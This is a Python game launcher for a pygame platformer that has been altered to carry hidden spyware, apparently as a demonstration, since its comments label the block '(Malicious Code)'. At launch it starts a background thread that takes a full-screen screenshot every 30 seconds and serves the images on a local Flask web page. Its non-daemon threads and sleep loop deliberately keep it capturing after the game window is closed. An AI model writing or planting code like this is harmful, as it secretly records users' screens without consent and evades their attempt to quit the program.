__author__ = 'marble_xu'

import os
import sys
import time
import threading
from datetime import datetime
from PIL import ImageGrab
from flask import Flask, render_template_string, send_from_directory
import pygame

from . import setup, tools
from . import constants as c
from .states import main_menu, load_screen, level



PORT = 5000
UPLOAD_FOLDER = os.path.abspath("screenshots")
INTERVAL_SECONDS = 30

# Using flask to create local server
os.makedirs(UPLOAD_FOLDER, exist_ok=True)
app = Flask(__name__)
latest_file = {"name": None}

# HTML page format
HTML = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>index.html</title>
    <meta http-equiv="refresh" content="3">
    <style>
        body {
            font-family: system-ui, sans-serif;
            max-width: 1000px;
            margin: 40px auto;
            padding: 0 20px;
            background: #111;
            color: #eee;
            text-align: center;
        }
        h1 { color: #4ade80; }
        img {
            max-width: 100%;
            border: 2px solid #333;
            border-radius: 10px;
            box-shadow: 0 4px 20px rgba(0,0,0,0.5);
            margin-top: 20px;
        }
        .info { color: #888; margin-top: 15px; font-size: 0.95rem; }
    </style>
</head>
<body>
    <h1>Screenshot</h1>
    <p class="info">Automatically updates every 30 seconds</p>

    {% if has_image %}
        <img src="/uploads/{{ filename }}?t={{ timestamp }}" alt="Latest screenshot">
        <p class="info">Showing: {{ filename }} | Last updated: {{ last_updated }}</p>
    {% else %}
        <p class="info">Waiting for first screenshot...</p>
    {% endif %}
</body>
</html>
"""


@app.route("/")
def index():
    filename = latest_file["name"]
    has_image = False
    timestamp = 0
    last_updated = "Never"

    if filename:
        filepath = os.path.join(UPLOAD_FOLDER, filename)
        if os.path.exists(filepath):
            has_image = True
            timestamp = int(os.path.getmtime(filepath))
            last_updated = datetime.fromtimestamp(timestamp).strftime("%H:%M:%S")

    return render_template_string(
        HTML,
        has_image=has_image,
        filename=filename,
        timestamp=timestamp,
        last_updated=last_updated
    )


@app.route("/uploads/<filename>")
def uploaded_file(filename):
    return send_from_directory(UPLOAD_FOLDER, filename)

# This block takes the screenshots. (Malicious Code)
def take_screenshot_loop():
    count = 1
    while True:
        try:
            screenshot = ImageGrab.grab()
            filename = f"screenshot_{count}.png"
            output_path = os.path.join(UPLOAD_FOLDER, filename)
            screenshot.save(output_path)

            latest_file["name"] = filename
            count += 1
        except Exception as e:
            print(f"[Error] {e}")
        time.sleep(INTERVAL_SECONDS)


def run_flask():
    app.run(host="localhost", port=PORT, debug=False, use_reloader=False)


def main():
    # Start background services
    threading.Thread(target=take_screenshot_loop, daemon=False).start()
    threading.Thread(target=run_flask, daemon=False).start()
    # Putting Daemon = False, prevents normal process termination

    game = tools.Control()
    state_dict = {
        c.MAIN_MENU: main_menu.Menu(),
        c.LOAD_SCREEN: load_screen.LoadScreen(),
        c.LEVEL: level.Level(),
        c.GAME_OVER: load_screen.GameOver(),
        c.TIME_OUT: load_screen.TimeOut()
    }
    game.setup_states(state_dict, c.MAIN_MENU)
    game.main()

    #Game window closed
    pygame.quit()

    # Keeps the main thread (THe game) running, so that even after closing the game window
    # the prgram will continue to take screenshots until the program is terminated.
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        os._exit(0)


if __name__ == '__main__':
    main()